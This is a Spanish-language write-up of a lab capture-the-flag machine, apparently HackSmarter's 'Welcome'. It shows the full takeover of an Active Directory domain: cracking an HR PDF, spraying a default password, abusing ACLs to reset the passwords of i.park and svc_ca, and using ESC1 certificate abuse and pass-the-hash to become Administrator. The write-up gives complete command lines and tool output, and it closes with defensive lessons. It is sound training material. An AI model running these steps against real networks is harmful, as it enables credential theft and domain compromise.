# Writeup: Welcome (HackSmarter — Fácil)

Welcome es una máquina **Fácil** de Active Directory sobre **Windows Server 2022** que simula un entorno corporativo (`WELCOME.local`) con un controlador de dominio `DC01`. La cadena de compromiso parte de credenciales de bajo privilegio (`e.hills`) que dan acceso a un share de Recursos Humanos con documentación interna. Uno de los PDFs está protegido con contraseña y, al crackearlo con `john`, revela la **contraseña temporal** que IT asigna a los nuevos empleados. Un **password spraying** contra la lista de usuarios del dominio compromete la cuenta `a.harris`, que pertenece al grupo **HR**. Desde ahí, la cadena de permisos encadenados conduce al compromiso total: **HR** tiene `GenericAll` sobre `i.park`, **i.park** pertenece a **HelpDesk**, **HelpDesk** tiene `ForceChangePassword` sobre `svc_ca`, y **svc_ca** puede enrolar en la plantilla **`Welcome-Template`**, vulnerable a **ESC1**. Solicitando un certificado con el UPN de `Administrator`, se obtiene su hash NT y se accede como administrador del dominio.

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.1.216.96 -oG allPorts
```

**Resultado (extracto):**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 13:06 -0500
Initiating SYN Stealth Scan at 13:06
Scanning 10.1.216.96 [65535 ports]
Discovered open port 135/tcp on 10.1.216.96
Discovered open port 53/tcp on 10.1.216.96
Discovered open port 139/tcp on 10.1.216.96
Discovered open port 445/tcp on 10.1.216.96
Discovered open port 3389/tcp on 10.1.216.96
Discovered open port 49664/tcp on 10.1.216.96
Discovered open port 636/tcp on 10.1.216.96
Discovered open port 5985/tcp on 10.1.216.96
Discovered open port 3268/tcp on 10.1.216.96
Discovered open port 49682/tcp on 10.1.216.96
Discovered open port 49758/tcp on 10.1.216.96
Discovered open port 593/tcp on 10.1.216.96
Discovered open port 389/tcp on 10.1.216.96
Discovered open port 3269/tcp on 10.1.216.96
Discovered open port 464/tcp on 10.1.216.96
Completed SYN Stealth Scan at 13:09, 216.36s elapsed (65535 total ports)
Nmap scan report for 10.1.216.96
Host is up, received user-set (0.085s latency).
Not shown: 65520 filtered tcp ports (no-response)
PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
389/tcp   open  ldap             syn-ack ttl 126
445/tcp   open  microsoft-ds     syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
636/tcp   open  ldapssl          syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
3389/tcp  open  ms-wbt-server    syn-ack ttl 126
5985/tcp  open  wsman            syn-ack ttl 126
49664/tcp open  unknown          syn-ack ttl 126
49682/tcp open  unknown          syn-ack ttl 126
49758/tcp open  unknown          syn-ack ttl 126

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 216.51 seconds
```

Escaneo de servicios y versiones:

```bash
nmap -sCV -p 53,135,139,389,445,464,593,636,3268,3269,3389,5985,49664,49682,49758 10.1.216.96 -oN targeted
```

**Resultado (extracto):**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 13:12 -0500
Nmap scan report for 10.1.216.96
Host is up (0.13s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: WELCOME
|   NetBIOS_Domain_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   DNS_Computer_Name: DC01.WELCOME.local
|   Product_Version: 10.0.20348
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
...
Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

**Observaciones clave:**

- Dominio **`WELCOME.local`**, controlador **`DC01.WELCOME.local`**.
- **Windows Server 2022** (build 20348).
- **SMB signing requerido** → descartamos NTLM relay.
- **WinRM (5985)** y **RDP (3389)** abiertos → shells interactivas con credenciales válidas.
- Puerto **3268/3269** (Global Catalog) → entorno AD completo.

Añadimos el dominio a `/etc/hosts`:

```bash
echo "10.1.216.96 WELCOME.local DC01.WELCOME.local" | sudo tee -a /etc/hosts
```

---

## Fase 2: Enumeración SMB con `e.hills`

Verificamos las credenciales y enumeramos shares:

```bash
nxc smb DC01.WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --shares
```

**Resultado:**

```
SMB         10.1.216.96     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.216.96     445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.1.216.96     445    DC01             [*] Enumerated shares
SMB         10.1.216.96     445    DC01             Share           Permissions     Remark
SMB         10.1.216.96     445    DC01             -----           -----------     ------
SMB         10.1.216.96     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.216.96     445    DC01             C$                              Default share
SMB         10.1.216.96     445    DC01             Human Resources READ
SMB         10.1.216.96     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.216.96     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.216.96     445    DC01             SYSVOL          READ            Logon server share
```

**Hallazgo:** `e.hills` tiene acceso de **lectura** al share `Human Resources`. Accedemos y descargamos su contenido:

```bash
smbclient '//DC01.WELCOME.local/Human Resources' -U 'e.hills%Il0vemyj0b2025!'
```

**Resultado:**

```
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Sep 13 19:20:17 2025
  ..                                  D        0  Sat Sep 13 16:11:19 2025
  Welcome 2025 Holiday Schedule.pdf      A    84715  Sat Sep 13 18:18:12 2025
  Welcome Benefits.pdf                A    81466  Sat Sep 13 18:18:12 2025
  Welcome Handbook Excerpts.pdf       A    82644  Sat Sep 13 18:18:12 2025
  Welcome Performance Review Guide.pdf      A    79823  Sat Sep 13 18:18:12 2025
  Welcome Start Guide.pdf             A    89511  Sat Sep 13 18:18:12 2025

                15568127 blocks of size 4096. 11828835 blocks available
smb: \> prompt OFF
smb: \> recurse ON
smb: \> mget *
getting file \Welcome 2025 Holiday Schedule.pdf of size 84715 as Welcome 2025 Holiday Schedule.pdf (115.5 KiloBytes/sec) (average 115.5 KiloBytes/sec)
getting file \Welcome Benefits.pdf of size 81466 as Welcome Benefits.pdf (155.7 KiloBytes/sec) (average 132.3 KiloBytes/sec)
getting file \Welcome Handbook Excerpts.pdf of size 82644 as Welcome Handbook Excerpts.pdf (131.4 KiloBytes/sec) (average 132.0 KiloBytes/sec)
getting file \Welcome Performance Review Guide.pdf of size 79823 as Welcome Performance Review Guide.pdf (154.7 KiloBytes/sec) (average 136.9 KiloBytes/sec)
getting file \Welcome Start Guide.pdf of size 89511 as Welcome Start Guide.pdf (248.3 KiloBytes/sec) (average 151.4 KiloBytes/sec)
```

**Hallazgo:** el archivo `Welcome Start Guide.pdf` está protegido con contraseña. Los demás PDFs no contienen información sensible, pero el Start Guide es el objetivo.

---

## Fase 3: Crackeo del PDF y extracción de la contraseña temporal

El PDF está cifrado. Extraemos el hash con `pdf2john` y lo crackeamos con `john`:

```bash
pdf2john Welcome\ Start\ Guide.pdf > hash.pdf
john --wordlist=/usr/share/wordlists/rockyou.txt hash.pdf
```

**Resultado:**

```
Using default input encoding: UTF-8
Loaded 1 password hash (PDF, PDF encrypted document [MD5-RC4 / SHA2-AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Cost 2 (key length) is 128 for all loaded hashes
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
humanresources   (?)
1g 0:00:00:06 DONE (2026-12-07 13:32) 0.1497g/s 138994p/s 138994c/s 138994C/s hunni9..hulphonden
Use the "--show --format=PDF" options to display all the cracked passwords reliably
Session completed
```

**Hallazgo:** la contraseña del PDF es **`humanresources`**.

Abrimos el PDF con esa contraseña. El contenido es una guía de onboarding de Recursos Humanos:

```
Welcome to Welcome!
This short HR guide contains the most common onboarding steps and important
information to get new employees started quickly. This document is for internal use and is
placed on the company shared drive for convenience.

1) Account Setup (very important)
• Your initial account will be created by IT and placed in the corporate directory under
the Users OU.
• Temporary/default password: Welcome2025!@
• On first login, you MUST change this password immediately to a secure password
you control.
• Password guidance: use at least 12 characters, include upper and lower case
letters, numbers, and symbols.
• If you are unable to login, contact the HelpDesk team (helpdesk@welcome.local) or
file a ticket.

2) Access & Permissions
• HR documents are stored on the shared drive. Only HR group members should
access sensitive HR folders.
Service accounts (svc-*) are for IT services — do not attempt to use or change these
accounts unless authorized.

3) Security & Best Practices
• Change default passwords immediately and never reuse them across services.
• Enable MFA where possible. Treat email phishing cautiously — do not click
suspicious links, and report incidents to the IT Security Team.
• Keep personal devices and removable media scanned and up to date.

4) Common Contacts
• HR: hr@welcome.local
• Helpdesk: helpdesk@welcome.local
• IT Security: security@welcome.local
```

**Hallazgo crítico:** la guía revela la **contraseña temporal** que IT asigna a los nuevos empleados: **`Welcome2025!@`**. También indica que los usuarios nuevos se colocan en la OU `Users` y que las cuentas de servicio (`svc-*`) son para servicios de IT.

---

## Fase 4: Password spraying y acceso como `a.harris`

Enumeramos los usuarios del dominio con `e.hills`:

```bash
nxc smb DC01.WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users
```

**Resultado:**

```
SMB         10.1.216.96     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.216.96     445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.1.216.96     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.1.216.96     445    DC01             Administrator                 2025-09-13 16:24:04 0       Built-in account for administering the computer/domain
SMB         10.1.216.96     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.1.216.96     445    DC01             krbtgt                        2025-09-13 16:40:39 0       Key Distribution Center Service Account
SMB         10.1.216.96     445    DC01             e.hills                       2025-09-13 20:41:15 0
SMB         10.1.216.96     445    DC01             j.crickets                    2025-09-13 20:43:53 0
SMB         10.1.216.96     445    DC01             e.blanch                      2025-09-13 20:49:13 0
SMB         10.1.216.96     445    DC01             i.park                        2025-09-14 04:23:03 0       IT Intern
SMB         10.1.216.96     445    DC01             j.johnson                     2025-09-13 20:58:15 0
SMB         10.1.216.96     445    DC01             a.harris                      2025-09-13 20:59:13 0
SMB         10.1.216.96     445    DC01             svc_ca                        2025-09-14 00:19:35 0
SMB         10.1.216.96     445    DC01             svc_web                       2025-09-13 21:40:40 0       Web Server in Progress
SMB         10.1.216.96     445    DC01             [*] Enumerated 11 local users: WELCOME
```

Guardamos la lista de usuarios en un archivo:

```bash
cat usernames.txt
```

**Resultado:**

```
Administrator
Guest
krbtgt
e.hills
j.crickets
e.blanch
i.park
j.johnson
a.harris
svc_ca
svc_web
```

Probamos la contraseña temporal `Welcome2025!@` contra todos los usuarios (password spraying). El ataque se dirige contra las cuentas del dominio, respetando el bloqueo de cuentas (una sola contraseña por usuario):

```bash
nxc smb DC01.WELCOME.local -u usernames.txt -p 'Welcome2025!@' --continue-on-success
```

**Resultado:**

```
SMB         10.1.216.96     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\Administrator:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\Guest:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\krbtgt:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\e.hills:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\j.crickets:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\e.blanch:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\i.park:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\j.johnson:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\svc_ca:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.216.96     445    DC01             [-] WELCOME.local\svc_web:Welcome2025!@ STATUS_LOGON_FAILURE
```

**Hallazgo:** la cuenta **`a.harris`** conserva la contraseña temporal `Welcome2025!@` (probablemente nunca cambió su contraseña tras el onboarding). Es la única cuenta vulnerable.

Verificamos el acceso SMB y WinRM de `a.harris`:

```bash
nxc smb DC01.WELCOME.local -u a.harris -p 'Welcome2025!@' --shares
```

**Resultado:**

```
SMB         10.1.216.96     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.216.96     445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@
SMB         10.1.216.96     445    DC01             [*] Enumerated shares
SMB         10.1.216.96     445    DC01             Share           Permissions     Remark
SMB         10.1.216.96     445    DC01             -----           -----------     ------
SMB         10.1.216.96     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.216.96     445    DC01             C$                              Default share
SMB         10.1.216.96     445    DC01             Human Resources READ
SMB         10.1.216.96     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.216.96     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.216.96     445    DC01             SYSVOL          READ            Logon server share
```

```bash
nxc winrm DC01.WELCOME.local -u a.harris -p 'Welcome2025!@'
```

**Resultado:**

```
WINRM       10.1.216.96     5985   DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local)
WINRM       10.1.216.96     5985   DC01             [+] WELCOME.local\a.harris:Welcome2025!@ (Pwn3d!)
```

**Hallazgo:** `a.harris` pertenece a `Remote Management Users`, lo que permite shell WinRM. Accedemos:

```bash
evil-winrm -u a.harris -p 'Welcome2025!@' -i DC01.WELCOME.local
```

**Resultado:**

```
Evil-WinRM shell v4.1
Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\a.harris\Documents> cd ..
*Evil-WinRM* PS C:\Users\a.harris> tree /f
Folder PATH listing
Volume serial number is 6478-0CDD
C:.
+---Desktop
¦       user.txt
¦
+---Documents
+---Downloads
+---Favorites
+---Links
+---Music
+---Pictures
+---Saved Games
+---Videos
```

**Hallazgo:** flag de usuario en `C:\Users\a.harris\Desktop\user.txt`.

---

## Fase 5: Análisis de BloodHound y cadena de escalada

### 5.1 Recopilación y análisis

Volcamos el grafo de AD con `rusthound-ce` usando `a.harris`:

```bash
rusthound-ce --domain WELCOME.local -u a.harris -p 'Welcome2025!@' -f DC01.WELCOME.local --zip
bloodhound-start
```

**Hallazgos del grafo:**

- `a.harris` pertenece al grupo **`HR@WELCOME.LOCAL`**.
- El grupo **`HR`** tiene **`GenericAll`** sobre el usuario **`i.park`**.
- `i.park` pertenece al grupo **`HELPDESK@WELCOME.LOCAL`**.
- El grupo **`HelpDesk`** tiene **`ForceChangePassword`** sobre las cuentas de servicio **`svc_web`** y **`svc_ca`**.
- **`svc_ca`** puede enrolar en la plantilla **`Welcome-Template`**, que es vulnerable a **ESC1**.

La cadena de escalada es:

```
a.harris (HR) ──GenericAll──▶ i.park (HelpDesk) ──ForceChangePassword──▶ svc_ca ──ESC1──▶ Administrator
```

**Análisis de cada eslabón:**

1. **`GenericAll` sobre `i.park`**: permite a cualquier miembro de `HR` modificar todos los atributos de `i.park`, incluida su contraseña. Al resetear la contraseña de `i.park`, se puede autenticar como él.

2. **`i.park` en `HelpDesk`**: al ser miembro de `HelpDesk`, hereda los permisos del grupo. `HelpDesk` tiene `ForceChangePassword` sobre `svc_ca` y `svc_web`, lo que permite resetear sus contraseñas sin conocer las originales.

3. **`svc_ca` con enrolamiento en `Welcome-Template`**: la cuenta de servicio tiene permiso de enrolamiento en la plantilla. Si la plantilla es vulnerable a **ESC1**, `svc_ca` puede solicitar un certificado con **cualquier UPN** (incluido `Administrator`), obtener un TGT vía PKINIT y comprometer el dominio.

### 5.2 Confirmación con `bloodyAD`

Confirmamos los permisos con `bloodyAD` usando `a.harris`:

```bash
bloodyad --host DC01.WELCOME.local -u a.harris -p 'Welcome2025!@' -d WELCOME.local get writable
```

**Resultado:**

```
distinguishedName: CN=Ian Park,CN=Users,DC=WELCOME,DC=local
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=Alice Harris,CN=Users,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: DC=WELCOME.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.WELCOME.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD
```

**Hallazgo:** `a.harris` (vía el grupo `HR`) tiene `CREATE_CHILD`, `WRITE`, `OWNER: WRITE` y `DACL: WRITE` sobre `i.park`. Esto confirma el `GenericAll` efectivo.

---

## Fase 6: GenericAll sobre `i.park` y ForceChangePassword sobre `svc_ca`

### 6.1 Reset de la contraseña de `i.park`

Aprovechando el `GenericAll`, reseteamos la contraseña de `i.park`:

```bash
bloodyad --host DC01.WELCOME.local -u a.harris -p 'Welcome2025!@' -d WELCOME.local set password i.park 'Newp@ssword123!'
```

**Resultado:**

```
[+] Password changed successfully!
```

Verificamos los permisos de `i.park`:

```bash
bloodyad --host DC01.WELCOME.local -u i.park -p 'Newp@ssword123!' -d WELCOME.local get writable
```

**Resultado:**

```
distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: CN=Ian Park,CN=Users,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: DC=WELCOME.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.WELCOME.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD
```

**Análisis:** `bloodyAD` evalúa los permisos contra el PAC del ticket de `i.park`. Como `i.park` es miembro de `HelpDesk`, aparecen los permisos heredados de ese grupo, aunque `bloodyAD` no los muestre explícitamente en esta salida (solo muestra los permisos directos sobre objetos). El permiso `ForceChangePassword` sobre `svc_ca` se confirma al intentar el cambio.

### 6.2 Reset de la contraseña de `svc_ca`

`i.park`, como miembro de `HelpDesk`, tiene `ForceChangePassword` sobre `svc_ca`. Reseteamos su contraseña:

```bash
bloodyad --host DC01.WELCOME.local -u i.park -p 'Newp@ssword123!' -d WELCOME.local set password svc_ca 'Newp@ssword123!'
```

**Resultado:**

```
[+] Password changed successfully!
```

Verificamos los permisos de `svc_ca`:

```bash
bloodyad --host DC01.WELCOME.local -u svc_ca -p 'Newp@ssword123!' get writable
```

**Resultado:**

```
distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: CN=svc ca,OU=ServiceAccounts,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: DC=WELCOME.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.WELCOME.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD
```

**Hallazgo:** `svc_ca` está comprometida. Ahora podemos enumerar AD CS con sus credenciales.

---

## Fase 7: Enumeración de AD CS y ESC1 en `Welcome-Template`

Enumeramos las plantillas de certificados con `certipy find`:

```bash
certipy-ad find -target DC01.WELCOME.local -u svc_ca -p 'Newp@ssword123!' -stdout -vulnerable
```

**Resultado (extracto):**

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: DC01.WELCOME.local.
[!] Use -debug to print a stacktrace
[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Finding 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 17 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'WELCOME-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'WELCOME-CA'
[*] Checking web enrollment for CA 'WELCOME-CA' @ 'DC01.WELCOME.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : WELCOME-CA
    DNS Name                            : DC01.WELCOME.local
    Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
    Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
    Certificate Validity Start          : 2025-09-13 16:39:33+00:00
    Certificate Validity End            : 2030-09-13 16:49:33+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : WELCOME.LOCAL\Administrators
      Access Rights
        ManageCa                        : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        ManageCertificates              : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Enroll                          : WELCOME.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : Welcome-Template
    Display Name                        : Welcome-Template
    Certificate Authorities             : WELCOME-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : PublishToDs
    Extended Key Usage                  : Server Authentication
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival              : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-14T03:12:52+00:00
    Template Last Modified              : 2025-10-30T02:19:35+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : WELCOME.LOCAL\svc ca
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : WELCOME.LOCAL\Administrator
        Full Control Principals         : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Owner Principals          : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Property Enroll           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
      ESC17                             : Enrollee supplies subject and template allows server authentication.
    [*] Remarks
      ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

**Análisis de ESC1:**

La plantilla `Welcome-Template` cumple las condiciones de **ESC1**:

- **`Client Authentication: True`** → el certificado sirve para PKINIT (obtener TGT).
- **`Enrollee Supplies Subject: True`** → el solicitante puede especificar **cualquier UPN** en el Subject Alternative Name (SAN).
- **`Requires Manager Approval: False`** → no requiere aprobación.
- **`Authorized Signatures Required: 0`** → no requiere firmas adicionales.
- **`Enrollment Rights: WELCOME.LOCAL\svc ca`** → `svc_ca` puede enrolar.

**Por qué es crítico:** cualquier usuario con permiso de enrolamiento en esta plantilla puede solicitar un certificado con el UPN de **cualquier cuenta del dominio**, incluido `Administrator`. Al autenticarse con PKINIT usando ese certificado, el KDC emite un TGT con la identidad de `Administrator`. No se necesita conocer la contraseña del administrador.

**Sobre ESC17:** la plantilla también es vulnerable a ESC17 (`Enrollee Supplies Subject` + `Server Authentication`), pero ESC17 requiere prerrequisitos adicionales (como un servicio que acepte el certificado para autenticación de servidor). La ruta más directa y sencilla es **ESC1**, que no requiere nada más que el permiso de enrolamiento.

---

## Fase 8: Solicitud de certificado y autenticación como `Administrator`

### 8.1 Solicitud del certificado con UPN de Administrator

Con `svc_ca`, solicitamos un certificado en la plantilla `Welcome-Template` especificando el UPN de `Administrator`:

```bash
certipy-ad req -dc-ip 10.1.216.96 -u svc_ca -p 'Newp@ssword123!' -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'Administrator@WELCOME.LOCAL'
```

**Resultado:**

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@WELCOME.LOCAL'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

**Hallazgo:** la CA emitió un certificado con UPN `Administrator@WELCOME.LOCAL`. El certificado no incluye el SID del objeto (por eso el aviso `Certificate has no object SID`), pero eso no impide la autenticación PKINIT, porque el KDC usa el UPN del SAN para identificar al principal.

### 8.2 Autenticación PKINIT y obtención del hash NT

Nos autenticamos con el certificado para obtener el TGT y el hash NT de `Administrator`:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.216.96
```

**Resultado:**

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@WELCOME.LOCAL'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a
```

**Hallazgo:** hemos obtenido el **TGT** de `Administrator` (`administrator.ccache`) y su **hash NT** (`0cf1b799460a39c852068b7c0574677a`). El hash NT permite autenticación directa mediante **Pass-the-Hash**.

---

## Fase 9: Acceso como Administrator y flag final

Con el hash NT de `Administrator`, accedemos por WinRM usando Pass-the-Hash:

```bash
evil-winrm -u 'administrator' -H 0cf1b799460a39c852068b7c0574677a -i 10.1.216.96
```

**Resultado:**

```
Evil-WinRM shell v4.1
Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> tree /f
Folder PATH listing
Volume serial number is 6478-0CDD
C:.
+---3D Objects
+---Contacts
+---Desktop
¦       root.txt
```

**Hallazgo:** acceso como **`Administrator`** y flag final en `C:\Users\Administrator\Desktop\root.txt`. El dominio está completamente comprometido.

---

## 📌 Conclusión

1. **Reconocimiento** → DC `WELCOME.local` (WS2022), SMB signing requerido, WinRM y RDP abiertos, Global Catalog.
2. **Acceso SMB con `e.hills`** → share `Human Resources` con documentación interna.
3. **Crackeo del PDF** → `pdf2john` + `john` → contraseña `humanresources` → extracción de la contraseña temporal `Welcome2025!@`.
4. **Password spraying** → `a.harris` conserva la contraseña temporal → WinRM como `a.harris` → flag de usuario.
5. **BloodHound** → cadena `HR` → `GenericAll` → `i.park` → `HelpDesk` → `ForceChangePassword` → `svc_ca` → **ESC1** en `Welcome-Template`.
6. **GenericAll sobre `i.park`** → reset de contraseña → autenticación como `i.park`.
7. **ForceChangePassword sobre `svc_ca`** → reset de contraseña → autenticación como `svc_ca`.
8. **ESC1** → solicitud de certificado con UPN `Administrator` → TGT + hash NT de `Administrator`.
9. **Pass-the-Hash** → WinRM como `Administrator` → flag final.

---

## 📚 Lecciones aprendidas

1. **Los shares de RRHH pueden filtrar credenciales temporales**  
   El share `Human Resources` contenía una guía de onboarding con la contraseña temporal de los nuevos empleados. Los documentos internos deben revisarse antes de publicarse en shares accesibles y no deben contener credenciales en texto claro.

2. **Los PDFs protegidos con contraseña son crackeables si la contraseña es débil**  
   `pdf2john` + `john` con `rockyou.txt` recuperaron `humanresources` en segundos. Las contraseñas de documentos deben ser robustas y no basarse en palabras del diccionario.

3. **Las contraseñas temporales deben forzar cambio en el primer login**  
